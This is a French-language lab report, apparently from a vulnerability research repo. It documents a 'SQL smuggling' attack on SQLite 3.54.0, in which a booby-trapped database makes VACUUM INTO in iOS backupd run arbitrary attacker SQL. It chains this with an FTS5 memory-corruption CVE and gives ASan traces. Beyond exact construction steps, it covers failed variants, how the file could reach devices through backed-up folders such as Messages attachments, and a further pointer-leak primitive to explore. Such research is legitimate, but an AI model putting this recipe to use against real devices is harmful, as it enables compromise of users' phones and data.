> Intégration Nobreak (22/12/2026) : le source `sim.c` est déplacé dans `src/probe/vacuum_probe.c` ; `run_tests.sh` le compile depuis là. Le test se rejoue depuis la racine avec `sh tests/run_local_smuggling.sh`.

# lab/sqlite — VACUUM « SQL smuggling » et chaîne FTS5 (SQLite 3.54.0)

Date : 22/12/2026. Périmètre : lab/sqlite uniquement.

## Objet

Vérifier, sur SQLite **3.54.0** (version exacte de `libsqlite3.dylib` d'iOS 27.3 et 27.3.1,
sha256 `9e269802171110a4d554559400ee7df90cd1ad849618186e6a157e88b2d4123e`), ce que fait
le chemin de compaction de backupd :

```
sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, NULL);
VACUUM main INTO '<fichier temporaire>';        // _sqlite3_db_copy_compact
```

Dans `vacuum.c`, VACUUM exécute le texte `sql` de `main.sqlite_schema` (type='table', puis
type='index') via `execSql()` si ce texte commence par `CRE` ou `INS` (majuscules).

## Résultat 1 — SQL smuggling confirmé, sans writable_schema

Une DB piégée peut être ouverte par une connexion **neuve en lecture seule, sans
`writable_schema`**, et faire exécuter par `VACUUM main INTO` une requête `SELECT`
arbitraire de l'attaquant.

Construction (`sim gen-select`) :

1. une **vue** nommée `pwn` existe dans `main` : `CREATE VIEW pwn AS SELECT 1 AS z;`
2. une ligne falsifiée de `sqlite_schema` : `type='table'`, `name='pwn'`, `tbl_name='pwn'`,
   `rootpage=N` avec **0 < N <= page_count**, et
   `sql = CREATE TABLE IF NOT EXISTS pwn AS <SELECT arbitraire>`.

Pourquoi ça passe :

- Au chargement du schéma (connexion normale) : `sqlite3CheckObjectName` voit
  type/name/tbl_name cohérents avec le CREATE TABLE ; `sqlite3StartTable` trouve la vue `pwn`
  existante et, à cause de `IF NOT EXISTS`, s'arrête sans rien construire ; le `AS SELECT`
  n'est jamais compilé à ce moment. Le schéma se charge sans erreur (`sim dump` OK).
- Pendant VACUUM, étape 1 (`db->init.iDb = <base vacuum>`), `execSql()` exécute la ligne :
  le schéma vacuum ne contient pas encore `pwn`, donc SQLite crée réellement la table dans
  la base vacuum et **exécute le SELECT**.

Preuve (`results/gen_select_transcript.txt`) :

```
$ sim run final_s.db final_s_out.db
VACUUM main INTO 'final_s_out.db': rc=0 extended=0 err=(none)
$ (sortie, lue avec writable_schema on)
table|pwn|3|CREATE TABLE pwn(v)     <- table créée dans la base vacuum par le CREATE ... AS SELECT
1|42                                 <- valeur 42 = SELECT 42 exécuté par VACUUM
2|1                                  <- ligne 1 = copie de la vue main.pwn (étape 3)
```

Trace `execSql` (build de debug, `sim_dbg`) :

```
execSql row sql=[CREATE TABLE victim(x)]
execSql row sql=[CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v]
```

## Résultat 2 — chaîne complète avec CVE-2026-154739 (ASan)

CVE-2026-154739 : FTS5 `pgsz=65536` + requête `NEAR` ⇒ over-read dans
`sqlite3Fts5GetVarint32()` puis écriture hors buffer (rapport SQLite du 16/12/2026 :
https://sqlite.org/bugs/forumpost/9c774e7435 ; correctif amont `bbbd431a20` du 16/12/2026,
**absent** de 3.54.0 et 3.55.0).

`sim gen-fts5` construit une DB piégée :

- table FTS5 `ft` (`tokenize=ascii`), `pgsz=65536`, les 2 lignes du reproducteur officiel ;
- vue `pwn` ;
- ligne falsifiée `type='table'`, `name='pwn'`, `rootpage=2`,
  `sql = CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM ft('NEAR(aa aa, 2147483600)') LIMIT 1`.

Résultat (`sim_asan run f5.db f5_out.db`, connexion **plain** READONLY, sans
`writable_schema`) : `results/asan_vacuum_fts5.txt`

```
ERROR: AddressSanitizer: heap-buffer-overflow ... READ of size 1
  #0 sqlite3Fts5GetVarint32          (sqlite3.c:269553)
  #1 sqlite3Fts5PoslistNext64
  #2 fts5LookaheadReaderNext
  #3 fts5ExprNearIsMatch
  #4 fts5ExprNearTest
  ...
  #14 execSql
  #16 execSqlF
  #17 sqlite3RunVacuum
```

Contrôle : la même requête en direct (`sim_asan query ...`) donne le même rapport
(`results/asan_direct_fts5.txt`). Sans ASan (`sim run`), VACUUM retourne `rc=0` et écrit la
sortie (corruption silencieuse ; pas de crash immédiat).

## Ce qui NE marche PAS (essais négatifs)

- Ligne `type='table'` avec `sql = INSERT ...` : refusée au chargement du schéma
  (`malformed database schema`) ; le texte doit commencer par `cr` et être un CREATE valide.
- Ligne `type='table'` avec `sql = CREATE TRIGGER ...` : refusée sur connexion normale
  (contrôle type/name/tbl_name) ; pendant VACUUM le contrôle est sauté (`WriteSchema`), le
  trigger est créé dans le schéma vacuum mais la recherche de table non qualifiée trouve
  d'abord `main.foo` (ordre temp, main, attachées) : `pTabSchema != pSchema`, le trigger ne
  se déclenche jamais sur `vacuum.foo`.
- `CREATE TABLE ... AS SELECT ...` **sans** `IF NOT EXISTS` + vue préexistante : rejeté au
  chargement (`pSelect` interdit pendant l'init).
- Ligne falsifiée avec `rootpage=0` : `coalesce(rootpage,1)>0` est faux (0 n'est pas NULL) ⇒
  ignorée par l'étape 1 de VACUUM.
- `rootpage > page_count` : `sqlite3InitCallback` signale « invalid rootpage » (non ignoré
  pendant VACUUM, qui n'a pas `NoSchemaError`).
- `--writable` (DBCONFIG_WRITABLE_SCHEMA=1) n'est pas nécessaire ; il l'est seulement pour
  relire les DB de sortie qui contiennent table + vue homonymes.

## Portée et limites

- Prouvé sur Linux x86_64 avec SQLite 3.54.0 compilé avec les options proches de la lib
  Apple (FTS5, FTS3/4, FTS3_TOKENIZER, RTREE, DBSTAT, etc. ; `pragma compile_options` Apple
  vu dans le binaire : ENABLE_FTS5, ENABLE_FTS3_TOKENIZER, OMIT_LOAD_EXTENSION, etc.).
- **Pas testé sur iPhone.** L'exploitation réelle (ASLR, PAC arm64e, heap grooming, contrôle
  de l'écriture OOB) n'est pas écrite. Le rapport ASan standard s'arrête à l'over-read de
  1 octet ; l'écriture hors buffer (`sqlite3Fts5PoslistSafeAppend`) n'apparaît qu'avec
  `-mllvm -asan-instrument-reads=false` selon le rapport SQLite.
- Le bug FTS5 est public depuis le 16/12/2026 ; ce n'est pas forcément celui utilisé par
  CVE-2026-145459 dans la nature (les crédits diffèrent). Le point commun est le
  **primitif** : toute base SQLite piégée traitée par backupd déclenche `VACUUM INTO` ⇒ SQL
  arbitraire dans backupd.
- Il faut encore placer la DB piégée dans un dossier sauvegardé traité par backupd
  (sur 27.3 : y compris `Library/SMS/Attachments` etc. ; sur 27.3.1 : dossiers Messages
  exclus, autres domaines encore traités) et déclencher une sauvegarde.

## Piste complémentaire (non exploitée ici)

Le SELECT arbitraire smuggled s'exécute en SQL de haut niveau : il peut donc appeler des
fonctions interdites dans les objets de schéma (« unsafe use »). Dans notre build 3.54.0
avec `SQLITE_ENABLE_FTS3_TOKENIZER`, `fts3_tokenizer('simple')` renvoie bien un blob
contenant un pointeur (ex. `C0D0FE39A0630000`) et la forme à 2 arguments
`fts3_tokenizer('zz', fts3_tokenizer('simple'))` enregistre un module tokenizer à partir
d'un pointeur arbitraire. Les chaînes de compile d'Apple libsqlite3 27.3 contiennent
`ENABLE_FTS3_TOKENIZER`, `ENABLE_FTS5`, `OMIT_LOAD_EXTENSION`, `ENABLE_DBSTAT_VTAB`,
`ENABLE_BYTECODE_VTAB`. À creuser (côté Apple : forme 2 args activée par défaut ?).

## Fichiers

- `sim.c` — générateur + harnais (modes `gen-basic`, `gen-select`, `gen-fts5`, `dump`,
  `query`, `run <db> <out> [--writable]`).
- `run_tests.sh` — compile `sim` (normal + ASan) contre l'amalgame 3.54.0 et rejoue les tests.
- `results/gen_select_transcript.txt`, `results/asan_direct_fts5.txt`,
  `results/asan_vacuum_fts5.txt`, `results/asan_vacuum_fts5_halt0.txt`.

## Rejouer

```
AMAL=/tmp/sqlite/amal354/sqlite-amalgamation-3540000 ./run_tests.sh
```

Amalgame : https://www.sqlite.org/2026/sqlite-amalgamation-3540000.zip (release 3.54.0 du
2026-10-09 ; SQLite 3.55.0 du 2026-12-07 n'est pas nécessaire).
